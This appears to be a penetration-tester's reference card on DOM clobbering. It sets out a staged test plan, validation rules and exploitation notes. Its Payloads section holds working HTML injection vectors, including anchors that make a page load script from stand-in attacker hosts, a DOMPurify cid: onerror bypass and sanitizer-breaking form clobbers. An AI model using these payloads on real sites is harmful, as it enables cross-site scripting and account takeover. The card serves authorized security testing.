# DOM Clobbering

`pentesting-web/xss-cross-site-scripting/dom-clobbering.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/dom-clobbering.md)

> HTML injection without script execution: attacker-controlled id/name attributes create or overwrite JavaScript globals, object properties, document properties and form fields, turning trusted-config reads into a remote script loader or breaking security-filter logic to achieve XSS.

## Fire when you see (fingerprints)
- App renders attacker HTML through a sanitizer that KEEPS id and name attributes (e.g. DOMPurify default)
- Client JS pattern var x = window.someObject || {} then uses x.prop in a sink (script.src, iframe.src, fetch, redirect)
- Filters/sanitizers that iterate element.attributes or read tagName/nodeName/parentNode
- Config read from window.<Name>Config consumed by createElement('script')
- DOMPurify version allowing cid: protocol (double-quote not URL-encoded)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a sink that renders attacker HTML through a sanitizer which KEEPS `id`/`name` (DOMPurify default), AND client JS that reads a global/config via `var x = window.someObject || {}` then uses `x.prop` in a sink (script.src / iframe.src / fetch / redirect) · *expect:* both halves present — an injection point surviving sanitization with id/name intact + JS that truthiness-reads a clobberable global · *→* pass: P1 · fail: no clobber-consuming JS, class not present here, stop.
- [P0.2] establish controlled attacker+victim accounts; proxy on; baseline the injection point and grep the bundle for the consuming JS. Confirm CSP allows the target origin (or has no restrictive `script-src`) — required for any loaded script to run; if CSP blocks it, the ceiling is filter-break only.

**P1 · Surface mapping**
- [P1.1] injection sinks that keep id/name through the sanitizer (profile fields, comments, rich-text, markdown→HTML).
- [P1.2] clobberable globals/config: `window.<Name>` / `window.<Name>Config` truthiness-read then fed to script.src / iframe.src / fetch / location.
- [P1.3] sanitizer logic iterating `element.attributes` or reading `tagName`/`nodeName`/`parentNode`, plus document-prop reads (`document.cookie`, `getElementById`/`querySelector` results) used in security decisions — clobber-to-bypass surfaces.

**P2 · Detection probes**
- [P2.1] *do:* inject `<a id=TARGET>` / duplicate ids at the sink, read `window.TARGET` in console · *expect:* resolves to a DOM node / HTMLCollection, not `undefined` · *→* pass: P3 · fail: globals not clobberable here, next.
- [P2.2] *do:* read the consuming branch in the bundle · *expect:* the property is truthiness-checked (`x.prop ||`, `if(x.prop)`) with no `typeof`/`instanceof` type guard · *→* pass: P3 · fail: type-checked, drop.
- [P2.3] *do:* identify the URL-valued sink coercing node→string and determine self-XSS vs cross-user render · *expect:* an anchor id stringifies to its `href` at the sink, and the injection renders in another user's/admin authed context (raises ceiling; self-only → note for P5) · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* baseline (no injection) vs one clobber anchor — set `window.someObject.url` via the single-level loader payload (see Payloads) and observe the sink read · *expect:* the sink deterministically consumes the attacker value (e.g. `script.src` becomes `//attacker/xss.js`) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* single-level clobber → remote script loader (`<a id=someObject href=//attacker/xss.js>`, see Payloads) so `script.src = someObject.url` · *expect:* attacker JS is fetched and runs a benign `alert`/DOM marker · *→* pass: P5. Floor: benign marker only.
- [P4.2] *do:* HTMLCollection-backed config — duplicate `id=<Config>` + `name=enabled` + `name=scriptUrl` anchors (see Payloads) so `config.enabled` is truthy and `config.scriptUrl` an href · *expect:* the trusted config path loads attacker script · *→* pass: P5. Floor: benign marker.
- [P4.3] *do:* filter bypass — clobber `.attributes`/`nodeName`/`tagName`/`parentNode` (e.g. `<input id=attributes>` inside a form, see Bypasses) to break the sanitizer loop · *expect:* a previously-filtered markup payload now survives → XSS · *→* pass: P5.
- [P4.4] *do:* DOMPurify `cid:` trick — `href="cid:"onerror=alert(1)//"` (see Payloads/Bypasses) · *expect:* the decoded double-quote escapes the attribute and `onerror` fires · *→* pass: P5. Floor: benign `alert`.

**P5 · Escalation & chaining**
- [P5.1] clobber → remote script loader / broken filter → full XSS; ride to a benign proof in the victim/admin context (stop at `alert`/DOM marker). Self-XSS → stored XSS by combining with IDOR/BOLA or a shared object to store+render as the victim (card Escalation). Pivot: idor.
- [P5.2] document-prop override — `document.write('<img name=cookie>')` overrides `document.cookie`, or `getElementById`/`querySelector` hijack via duplicate id + `display:none` — to defeat a client-side security check; CSP bypass via DOM clobbering (card Related). Pivot: dom-xss / csp-bypass.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline sink value (no injection) + the injected markup + console read of the clobbered global (`window.TARGET` = node/HTMLCollection) + before/after sink value (legit `script.src` vs `//attacker`) + raw req/resp of the stored injection + screenshot of the benign alert/marker in the victim/admin render + HAR. Re-confirm CSP permits the loaded script's origin (else downgrade to filter-break). Run the 8-gate. Severity = demonstrated ceiling — broken-filter-only < confirmed script execution < cross-user stored XSS.

**P7 · Write-back**
- record confirmed / refuted (sanitizer strips id+name, config type-checked, or CSP blocks the script) / blocked-by-control + evidence path to this card's `## Live results` and engagement memory; note the sanitizer version + the config property name. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context headless browser replays the stored/reflected `id`/`name` injection and observes a benign DOM marker EXECUTE at the sink — attacker JS loaded via the clobbered `script.src`/`iframe.src` runs a sentinel (`window.__x=1` / `console.log`), or the DOMPurify `cid:` `onerror` fires — not that the clobbering markup merely appears in HTML. `window.TARGET` resolving to a node/HTMLCollection in console is a precondition, not the finding. For the filter-break and document-prop rungs the signal is a previously-blocked payload now EXECUTING its marker, or the client-side security decision provably flipping, present only with the clobber. Confirm only when the loaded script's origin is permitted by CSP (else the ceiling is filter-break, recorded as such).
- **Success shapes:** single-level loader (`<a id=someObject href=//attacker/xss.js>` → `script.src=someObject.url`); HTMLCollection-backed config (duplicate `id=<Config>` + `name=enabled` + `name=scriptUrl` → truthy config + href member → remote script loader); DOMPurify `cid:` double-quote decode (`href="cid:&quot;onerror=alert(1)//"` → attribute escape → `onerror`); filter-break (`<input id=attributes>` in a form, or clobbered `nodeName`/`tagName`/`parentNode` → sanitizer loop breaks → markup survives → marker executes); document-prop / selector hijack (`document.write('<img name=cookie>')`, or duplicate-id `<html>`/`<body>`/svg `<foreignobject>` with `display:none` → `getElementById`/`querySelector` returns the attacker node → a client-side security check is defeated). Only `embed`/`form`/`iframe`/`image`/`img`/`object` clobber via `name`; a sink that type-checks the global (`typeof`/`instanceof`) is a true negative. A shape missing here is not a negative for the others.
- **Benign proof (floor):** benign DOM marker only (`window.__x`/`console.log`), never `alert/confirm/prompt`; one clobber at one sink; self-XSS stays self-XSS until a cross-user store+render is actually demonstrated (ride to the victim/admin render only via a proven IDOR/BOLA/shared-object path); stop at the first marker execution — no payload beyond the sentinel.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: broken-filter-only / self-XSS with no victim path = Low/Medium; confirmed attacker-JS execution in the page = High; a STORED clobber executing in another controlled user's/admin context = the higher High/Critical ceiling (session action / ATO only if it actually lands). CSP permitting the loaded origin is recorded as precondition, not folded into the band.
- **Fallback:** clean deterministic oracle (headless marker execution at the sink; for the security-check-defeat rung, the client-side decision observably flipping on the clobber vs baseline).

**Dedup:** per-input · key = each injection sink that survives sanitization with `id`/`name` intact × the clobbered global/config property (or defeated selector/document-prop) it feeds — host + route-template + the stored field + the target name — each its own sanitizer/type-guard fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject <a id=TARGET> / duplicate ids and check whether window.TARGET becomes a DOM node / HTMLCollection
- Check if the vulnerable config property is only truthiness-checked, not type-checked
- Identify URL-valued sinks that coerce a DOM node to string (anchors stringify to href)
- Test whether injection is self-XSS (own storage) or renders in another user's authenticated context


## Exploitation
- Global creation: <form id=x> makes document.x; <a href=... id=x> makes x stringify to its href (controllable string)
- Arrays/attributes: nested <a id=x>/<a id=x name=y href=...> gives x[1] and x.y; 3rd level via <form id=x name=y><input id=z value=...>; deeper via iframe srcdoc (with <style>@import to delay render) and html-encoded nested iframes
- Clobber window.someObject with <a id=someObject href=//evil/xss.js> so script.src=someObject.url loads attacker JS
- HTMLCollection-backed config: duplicate id=<Config> plus name=enabled / name=scriptUrl anchors make config.enabled truthy and config.scriptUrl an href -> remote script loader
- Filter bypass: clobber .attributes / nodeName / tagName / parentNode to break sanitizers looping those properties; <input id=attributes> inside a form hides real attributes
- Clobber document props: document.write('<img name=cookie>') overrides document.cookie; override document.body/children/querySelector
- Override getElementById/querySelector results by injecting <html>/<body>/svg<foreignobject><html> with duplicate id (hide others with CSS display:none)
- Form clobbering: textarea/button with form=<otherFormId> and formaction/formmethod to inject values and a submit button


## Escalation
- DOM clobbering primitive -> remote script loader (script.src coerces anchor to href) -> full XSS
- Break security filter -> bypass sanitization -> XSS
- Self-XSS -> stored XSS in victim/admin context by combining with IDOR/BOLA, predictable session cookies, or shared objects to store+render payload as the victim


## Bypasses
- DOMPurify cid: protocol trick: href="cid:"onerror=alert(1)//" - encoded double-quote decoded at runtime escapes the attribute to create onerror
- <input id=attributes> inside a form defeats sanitizers that inspect form.attributes
- <style>@import delay so iframe srcdoc renders before the script reads the clobbered value


## Payloads
```
<a id=someObject href=//malicious-website.com/malicious.js></a>
<a id=PixelAnalyticsConfig></a><a id=PixelAnalyticsConfig name=enabled></a><a id=PixelAnalyticsConfig name=scriptUrl href=https://attacker.tld/xss.js></a>
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">
<form id=x name=y><input id=z value=controlled></form><form id=x></form>  // x.y.z.value
<div style=display:none id=cdnDomain>test</div><html id=cdnDomain>clobbered</html>  // getElementById/querySelector hijack
<textarea form=id-other-form name=info>";alert(1);//</textarea><button form=id-other-form formaction=/edit formmethod=post>
```


## Tools
- DOMPurify (both the sanitizer being bypassed and reference for cid: behavior)


## Notes
- Only embed, form, iframe, image, img, object can clobber globals via the name attribute
- form element stringifies to [object HTMLFormElement]; anchor stringifies to its href - anchors are what give a controllable string value
- Exploitable because code checks truthiness not types, duplicate ids produce HTMLCollection, name attrs become collection members, and URL sinks coerce nodes to strings
- CSP allowing the target origin (or no restrictive script-src) is required for the loaded script to run


## Related
- iframes-in-xss-and-csp.md (form attributes-clobbering CTF example)
- Bypassing CSP via DOM clobbering
- DOMPurify bypass chains
